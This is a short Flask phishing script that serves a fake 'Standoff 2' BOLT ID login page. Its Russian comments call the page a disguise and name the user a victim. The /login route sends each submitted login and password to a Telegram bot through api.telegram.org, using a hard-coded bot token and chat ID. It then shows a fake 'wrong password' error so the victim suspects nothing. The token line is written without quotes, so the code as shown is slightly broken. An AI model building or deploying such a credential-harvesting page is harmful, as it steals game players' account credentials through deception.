from flask import Flask, request, render_template_string
import os, requests

app = Flask(__name__)

@app.route('/')
def index():
    # Красивая страница входа (маскировка)
    return """
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Standoff 2</title>
        <style>
            body { background: #0a0a0a; color: #fff; font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; text-align: center; }
            .box { width: 90%; max-width: 350px; }
            .logo { color: #f39c12; font-size: 28px; font-weight: 900; margin-bottom: 10px; }
            .sub { color: #888; font-size: 14px; margin-bottom: 30px; }
            input { width: 100%; padding: 15px; margin-bottom: 15px; background: #1a1a1a; border: 1px solid #333; border-radius: 8px; color: #fff; box-sizing: border-box; font-size: 16px; }
            button { width: 100%; padding: 15px; background: #f39c12; color: #000; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; margin-top: 10px; }
        </style>
    </head>
    <body>
        <div class="box">
            <div class="logo">STANDOFF 2</div>
            <div class="sub">Вход в аккаунт BOLT ID</div>
            <form action="/login" method="POST">
                <input type="text" name="login" placeholder="Email или телефон" required>
                <input type="password" name="password" placeholder="Пароль" required>
                <button type="submit">ВОЙТИ</button>
            </form>
        </div>
    </body>
    </html>
    """

@app.route('/login', methods=['POST'])
def login():
    login = request.form.get('login')
    password = request.form.get('password')
    
    # ТВОИ ДАННЫЕ ДЛЯ ТЕЛЕГРАМА:
    TG_TOKEN = 9196092791:AAF850calPI3roluvyFvvqy6UZ2R281SF1o
    TG_CHAT = 8548111784
    
    # Отправка в ТГ
    text = f"🎯 Новый вход!\nЛогин: {login}\nПароль: {password}"
    try:
        requests.post(f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage", 
                      json={'chat_id': TG_CHAT, 'text': text}, timeout=5)
    except:
        pass
        
    # Фейковая ошибка, чтобы жертва ничего не поняла
    return """
    <!DOCTYPE html>
    <html>
    <body style="background:#0a0a0a; color:#fff; text-align:center; padding-top:50px; font-family:sans-serif;">
        <h2 style="color:#e74c3c;">Неверный логин или пароль</h2>
        <p><a href="/" style="color:#f39c12;">Попробовать снова</a></p>
    </body>
    </html>
    """

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
